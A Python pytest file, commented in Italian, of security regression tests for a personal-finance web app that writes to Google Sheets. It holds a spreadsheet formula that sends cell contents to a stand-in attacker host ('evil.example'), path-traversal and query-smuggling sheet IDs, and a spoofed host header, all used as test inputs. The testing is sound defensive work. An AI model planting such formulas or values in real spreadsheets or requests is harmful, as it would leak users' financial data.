"""Test di sicurezza: ognuno fallisce se il fix corrispondente viene tolto."""
import json
import re
from pathlib import Path

import pytest
import requests
from fastapi.testclient import TestClient

from backend.app import app
from backend.domain.scrittura import celle_riga_nuova, matrice_preset_investimenti, righe_scheda, solo_testo
from backend.domain.soglie import matrice_soglie
from backend.models.foglio import scheda
from backend.routes import banca
from backend.security import accesso
from backend.services import scritture
from backend.services.google_sheets import ErroreSheets, GoogleSheets

RADICE = Path(__file__).resolve().parents[2]
client = TestClient(app)
FORMULA = '=IMPORTDATA("https://evil.example/?x="&A1)'


@pytest.fixture(autouse=True)
def ambiente(monkeypatch):
    for nome, valore in {"CRON_SECRET": "cron-di-prova", "WALLY_EMAIL_PROPRIETARI": "io@example.com, Lei@example.com",
                         "VITE_GOOGLE_OAUTH_CLIENT_ID": "client-wally",
                         "EB_REDIRECT_URL": "https://wally.example/api/banca/callback"}.items():
        monkeypatch.setenv(nome, valore)


# --- Accesso ----------------------------------------------------------------

def test_ogni_rotta_senza_token_risponde_401(monkeypatch):
    """Vale anche per le rotte future: una rotta nuova senza controllo fa fallire il test."""
    def vietata(*a, **k):
        raise AssertionError("chiamata verso l'esterno senza autorizzazione")
    monkeypatch.setattr(requests, "request", vietata)
    monkeypatch.setattr(requests, "post", vietata)
    corpo = {"foglio": "f", "scheda": "Uscite", "record": {}, "variazioni": {}, "voci": [], "mese": "x", "nome": "x",
             "assetClass": "x", "dati": {}, "aggiornamenti": [], "banca": "UniCredit"}
    provate = 0
    for percorso, metodi in app.openapi()["paths"].items():
        if percorso == "/api/banca/callback":
            continue  # ci arriva la banca: è protetta dallo state firmato (test_accesso.py)
        if percorso == "/api/passkey/entra/sfida":
            continue  # dà solo un numero casuale a chi deve ancora entrare (test_passkey.py)
        for metodo in metodi:
            res = client.request(metodo.upper(), percorso, params={"foglio": "f"},
                                 json=None if metodo == "get" else corpo)
            assert res.status_code == 401, (metodo, percorso, res.status_code, res.text)
            provate += 1
    assert provate >= 15


@pytest.mark.parametrize("info, atteso", [
    ({"aud": "client-wally", "email": "io@example.com", "email_verified": "true"}, True),
    ({"aud": "client-wally", "email": "LEI@example.com", "email_verified": "true"}, True),
    ({"aud": "client-wally", "email": "lettore@example.com", "email_verified": "true"}, False),
    ({"aud": "altra-app", "email": "io@example.com", "email_verified": "true"}, False),
    ({"aud": "client-wally", "email": "io@example.com", "email_verified": "false"}, False),
    ({"aud": "client-wally"}, False),
    (None, False),  # Google rifiuta il token
])
def test_proprietario_solo_se_email_e_app_sono_giuste(monkeypatch, info, atteso):
    class Risposta:
        ok = info is not None

        def json(self):
            return info

    monkeypatch.setattr(accesso.requests, "post", lambda url, data, timeout: Risposta())
    # Il vecchio controllo (saper leggere il foglio) qui direbbe sempre di sì.
    monkeypatch.setattr(accesso.requests, "get", lambda *a, **k: type("R", (), {"ok": True})())
    richiesta = type("Richiesta", (), {"headers": {"authorization": "Bearer t"}})()
    assert accesso.da_proprietario(richiesta) is atteso


def test_senza_elenco_dei_proprietari_non_si_entra(monkeypatch):
    monkeypatch.delenv("WALLY_EMAIL_PROPRIETARI")
    richiesta = type("Richiesta", (), {"headers": {"authorization": "Bearer t"}})()
    with pytest.raises(RuntimeError):
        accesso.da_proprietario(richiesta)


# --- Formule iniettate ------------------------------------------------------

@pytest.mark.parametrize("testo", [FORMULA, "+A1", "-A1", "@SUM(A1)", "  =A1", "\t=A1", "\n=A1", "-1+IMPORTDATA(A1)"])
def test_solo_testo_blocca_le_formule(testo):
    assert solo_testo(testo) == f"'{testo}"


@pytest.mark.parametrize("valore", ["Pane", "", "-12,50", "+3", "1.234,56", 5, -2.5, None, True])
def test_solo_testo_non_tocca_il_resto(valore):
    assert solo_testo(valore) is valore


def _formule(celle):
    return [v for r in celle for v in r if isinstance(v, str) and v.lstrip().startswith("=")]


@pytest.mark.parametrize("titolo", ["Uscite", "Entrate", "Trasferimenti", "Analisi consumi"])
def test_riga_nuova_senza_formule_dal_record(titolo):
    s = scheda(titolo)
    celle = celle_riga_nuova(s, {c: FORMULA for c in s.campi}, 5, [])
    assert _formule([c["values"][0] for c in celle]) == []


def test_dati_base_senza_formule():
    s = scheda("Preset Uscite Ricorrenti")
    assert _formule(righe_scheda(s, [{c: FORMULA for c in s.campi}])) == []
    assert _formule(matrice_preset_investimenti([{"broker": FORMULA, "strumento": FORMULA, "importo": FORMULA}])) == []
    assert _formule(matrice_soglie([{"categoria": FORMULA, "percentuale": 10}])) == []


def test_strumento_nuovo_senza_formule():
    class Finto:
        celle = []

        def leggi_valori(self, foglio, intervallo, render=None):
            if intervallo.endswith("!1:1"):
                return [["Mese", "A", "B", "Importo investito Mensile"]]
            return [["Mese"], ["ottobre 2026"]] if intervallo.endswith("!A:A") else [["=SUM(B2:C2)"]]

        def proprieta_schede(self, foglio):
            return [{"sheetId": 1, "title": "Scalable"}]

        def modifica_struttura(self, foglio, richieste):
            pass

        def scrivi_celle(self, foglio, celle):
            self.celle = celle

    finto = Finto()
    scritture.aggiungi_strumento(finto, "f", "Scalable", FORMULA, FORMULA, "ottobre 2026", 10)
    assert len(finto.celle) == 3 and _formule([c["values"][0] for c in finto.celle]) == []


# --- Indirizzi --------------------------------------------------------------

@pytest.mark.parametrize("foglio", ["../../drive/v3/files", "abc/values:batchClear?x=", "abc?x", "abc#x", "a b", "", "abc\n"])
def test_id_del_foglio_non_cambia_l_indirizzo(monkeypatch, foglio):
    def vietata(*a, **k):
        raise AssertionError("richiesta partita con un id non valido")
    monkeypatch.setattr(requests, "request", vietata)
    with pytest.raises(ErroreSheets):
        GoogleSheets("t").titoli_schede(foglio)


def test_callback_non_segue_l_host_e_non_mostra_errori_interni(monkeypatch):
    def esplode(*a, **k):
        raise RuntimeError("dettaglio-interno IT00SEGRETO")
    monkeypatch.setattr(banca, "chiama_eb", esplode)
    res = client.get("/api/banca/callback", params={"state": accesso.crea_state("UniCredit", "IT"), "code": "c"},
                     headers={"x-forwarded-host": "evil.example", "host": "evil.example"}, follow_redirects=False)
    assert res.status_code == 302
    assert res.headers["location"].startswith("/?banca=errore")
    assert "SEGRETO" not in res.headers["location"] and "evil" not in res.headers["location"]


def test_stato_non_sovrascrive_le_intestazioni():
    res = client.post("/api/banca/movimenti/stato", headers={"Authorization": "Bearer t"},
                      json={"foglio": "f", "aggiornamenti": [{"riga": 1, "stato": "x"}]})
    assert res.status_code == 422


# --- Configurazione ---------------------------------------------------------

def test_documentazione_delle_rotte_spenta():
    assert client.get("/api/docs").status_code == 404
    assert client.get("/api/openapi.json").status_code == 404


def _intestazioni(percorso):
    regole = json.loads((RADICE / "vercel.json").read_text("utf-8")).get("headers", [])
    return {h["key"]: h["value"] for r in regole if re.fullmatch(r["source"], percorso) for h in r["headers"]}


def test_intestazioni_di_sicurezza():
    pagina = _intestazioni("/")
    csp = dict(d.split(" ", 1) for d in pagina["Content-Security-Policy"].split("; "))
    assert "unsafe" not in csp["script-src"] and "*" not in csp["script-src"]
    assert csp["frame-ancestors"] == csp["object-src"] == "'none'"
    assert pagina["X-Content-Type-Options"] == "nosniff"
    assert _intestazioni("/api/fogli/dati")["Cache-Control"] == "no-store"
    # Firebase mette /__/auth/iframe in un iframe: lì il blocco romperebbe il login.
    assert _intestazioni("/__/auth/iframe") == {}


def test_il_login_non_chiede_tutto_drive():
    assert "auth/drive" not in (RADICE / "frontend/src/lib/googleAuth.ts").read_text("utf-8")
